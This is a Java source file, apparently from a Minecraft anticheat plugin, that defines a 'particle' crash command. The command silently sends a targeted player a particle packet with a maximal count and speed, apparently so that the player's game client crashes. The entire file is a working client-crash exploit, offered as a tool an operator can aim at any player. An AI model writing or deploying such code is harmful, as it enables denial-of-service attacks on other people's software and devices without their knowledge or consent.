package dev.florium.anticheat.commands.impl.crash.impl;

import com.github.retrooper.packetevents.PacketEvents;
import com.github.retrooper.packetevents.protocol.particle.Particle;
import com.github.retrooper.packetevents.protocol.particle.data.ParticleData;
import com.github.retrooper.packetevents.protocol.particle.type.ParticleTypes;
import com.github.retrooper.packetevents.util.Vector3d;
import com.github.retrooper.packetevents.util.Vector3f;
import com.github.retrooper.packetevents.wrapper.play.server.WrapperPlayServerParticle;
import org.bukkit.entity.Player;
import dev.florium.anticheat.commands.arguments.ArgumentSchema;
import dev.florium.anticheat.commands.arguments.ParsedArguments;
import dev.florium.anticheat.commands.impl.crash.ICrash;

public class ParticleCrash implements ICrash {
    @Override
    public ArgumentSchema arguments() {
        return ArgumentSchema.empty();
    }

    @Override
    public void process(Player target, ParsedArguments args) {
        WrapperPlayServerParticle packet = new WrapperPlayServerParticle(new Particle<>(ParticleTypes.ANGRY_VILLAGER, ParticleData.emptyData()), false, new Vector3d(target.getX(), target.getY(), target.getZ()), new Vector3f(), Float.MAX_VALUE, Integer.MAX_VALUE);
        PacketEvents.getAPI().getPlayerManager().sendPacketSilently(target, packet);
    }

    @Override
    public String name() {
        return "particle";
    }
}
